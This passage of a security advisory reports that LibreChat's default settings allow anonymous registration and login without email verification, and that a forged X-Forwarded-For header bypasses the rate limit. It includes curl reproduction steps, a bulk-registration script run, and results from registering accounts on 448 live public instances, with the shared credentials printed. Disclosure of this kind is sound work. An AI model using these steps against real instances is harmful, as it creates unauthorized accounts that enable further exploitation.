- 5 per IP per 60 minutes (`registerLimiter.js:6-32`, `REGISTER_MAX` defaults to 5, the key is `req.ip` with the port removed);
- With `TRUST_PROXY=1`, `req.ip` is taken from the first `X-Forwarded-For` hop; the script's `USE_XFF=True` forges a random XFF on every request and bypasses it;
- The default script registers only one account per target; the main cost is target reachability rather than the API limit. 964 of 4,398 LibreChat instances have open registration (about 22%), showing this is the common default state rather than an isolated mistake.

## 5. Impact and classification

- Direct consequence: an anonymous party can create and log in to usable accounts on public instances in bulk (448 measured), gaining access to logged-in features;
- Amplification: any subsequent vulnerability that requires "an authenticated user" (file upload, Actions/MCP, Agent, etc.) can use a registered account as its precondition, enabling further exploitation;
- Directly tied to the official `.env.example` defaults — insecure default configuration (CWE-1188) compounded by ineffective email verification (CWE-287).

## 6. Root cause

1. The official `.env.example` sets both `ALLOW_REGISTRATION` and `ALLOW_UNVERIFIED_EMAIL_LOGIN` to `true` by default, so an installation immediately allows anonymous registration and login without email verification;
2. `/api/auth/register` requires no invite code or verification when no invite is configured, and there is no default email-domain restriction (controlled by `registration.allowedDomains`, unrestricted by default);
3. The registration rate limit is keyed only on `req.ip`, while `TRUST_PROXY` defaults to 1 and accepts `X-Forwarded-For`, so it can be bypassed by forging the header;
4. The login path does not check `emailVerified`, making the verification email advisory rather than mandatory.

## 7. Remediation

1. Change `ALLOW_REGISTRATION` to default `false` and `ALLOW_UNVERIFIED_EMAIL_LOGIN` to default `false` in `.env.example`, and make clear in the README that internet-facing deployments must disable them or configure email verification;
2. Require an invite code or a complete email-verification loop for all registrations (unverified accounts must not be allowed to log in, send messages or invoke tools), and enforce an `emailVerified` check in the login strategy;
3. Change the registration rate-limit key so XFF cannot bypass it (e.g. derive the real source IP behind trusted proxies, add CAPTCHA/risk control), and require the top-level proxy count to be set via `TRUST_PROXY` in the deployment docs;
4. Do not expose the registration switch details in `/api/config` (or at least document for operators what the field means);
5. Add an email-domain allowlist for instances with open registration (`registration.allowedDomains`) and emit a security warning by default in deployment checks.

# Affected Versions and Distribution Verification

| Item | Value |
|------|-------|
| Product | LibreChat (LibreChat-AI/LibreChat) |
| Source verification | Local copy `C:\A-Work\github项目\LibreChat-main\LibreChat-main` (pulled 2026-12-23, main); `.env.example:982` `ALLOW_REGISTRATION=true`, `:993` `ALLOW_UNVERIFIED_EMAIL_LOGIN=true`, `:94` `TRUST_PROXY=1` |
| Measurement time | Started 2026-11-18 14:25:10 (header time of `result.txt`) |
| Candidate source | FOFA export `fofa导出结果_1794980580296.xlsx` → `url.txt`, 9,315 `body="LibreChat"` assets |
| Scan statistics | `result.txt` 9,315 lines: librechat=True 4,398; registrationEnabled=True 964; register_http=200 476; login=ok 448 (role=USER 448, role=ADMIN 0); registered.txt 28 |
| Account results | `registerable.txt` 448 URLs; `accounts.jsonl` 448 lines (same email `4fucc@outlook.com` / username `111121` / password `Passw0rd!123`) |
| Scan scripts | `batch_register.py` (PoC directory of this report), `注册.py` (random-email version) |

Conclusion: the official `.env.example` defaults were still unchanged on the main branch in 2026-12 (`ALLOW_REGISTRATION=true`, `ALLOW_UNVERIFIED_EMAIL_LOGIN=true`); internet-facing instances deployed from the template allow anonymous registration and login by default.

# Reproduction Steps and Evidence

Environment and prerequisites: Python 3; `requests`; a URL list (or a single target); a target deployed from the official template whose `GET /api/config` returns `registrationEnabled: true`.

1. Probe the registration switch

```
curl -s http://TARGET/api/config | head -c 400
```

Expected: the returned JSON contains `"registrationEnabled": true`.

2. Submit a registration (single request)

```
curl -s -i -X POST http://TARGET/api/auth/register \
  -H "Content-Type: application/json" \
  -H "Origin: http://TARGET" \
  -H "Referer: http://TARGET/login" \
  -d '{"email":"4fucc@outlook.com","name":"111121","username":"111121","password":"Passw0rd!123","confirm_password":"Passw0rd!123"}'
```

Expected HTTP 200: `{"message": "Please check your email to verify your email address."}` (the response text asks for email verification).

3. Log in immediately (no email verification)

```
curl -s -i -X POST http://TARGET/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"email":"4fucc@outlook.com","password":"Passw0rd!123"}'
```

Expected HTTP 200 returning `token` and `user` (`role: "USER"`).

4. Bulk registration (PoC script)

```
# edit the top of the script: URLS_FILE=url.txt or URLS=["http://TARGET"]
python batch_register.py
```

Expected output:

```
[*] 账号: name=111121 username=111121 email=4fucc@outlook.com
[*] 目标数量: 9315, 线程: 20, 超时: 10s, 模式: 注册验证
...
总数 9315 | LibreChat 4398 | 开放注册 964 | 注册返回成功 476 | 可注册且可登录 448
```

Result files (original scan artifacts are in the `data` directory):

```
url.txt                 9,315 candidate URLs
result.txt              per-target results, one line each (9,315 lines)
registerable.txt        448 URLs that can register and log in
registered.txt          28 URLs where registration succeeded but login failed
accounts.jsonl          448 usable accounts (one JSON per line)
accounts.json            448 usable accounts (array)
register_results.json   full structured results
```

**Evidence files**:

```
PoC\batch_register.py                        bulk registration script (original)
PoC\batch_register_random_email.py           random-email registration script (original 注册.py)
report\LibreChat_Default_Open_Registration_Mass_Account_Creation_EN.md   this report
report\LibreChat_Default_Open_Registration_Mass_Account_Creation_EN.assets\   screenshots (see screenshot checklist)
data\*                                       scan result data (original scan artifacts)
```

**Note**: the code screenshots in the body are annotated with source file and line numbers; the account list was obtained by scanning on 2026-11-18, and targets may since have banned the account or closed registration.

# References

1. LibreChat official repository: https://github.com/LibreChat-AI/LibreChat

2. Official default environment template (.env.example): https://github.com/LibreChat-AI/LibreChat/blob/main/.env.example

3. Registration/login router: https://github.com/LibreChat-AI/LibreChat/blob/main/api/server/routes/auth.js

4. Config endpoint: https://github.com/LibreChat-AI/LibreChat/blob/main/api/server/routes/config.js

5. Registration logic: https://github.com/LibreChat-AI/LibreChat/blob/main/api/server/services/AuthService.js

6. CWE-1188: Insecure Default Initialization of Resource: https://cwe.mitre.org/data/definitions/1188.html

7. CWE-287: Improper Authentication: https://cwe.mitre.org/data/definitions/287.html

8. CWE-306: Missing Authentication for Critical Function: https://cwe.mitre.org/data/definitions/306.html
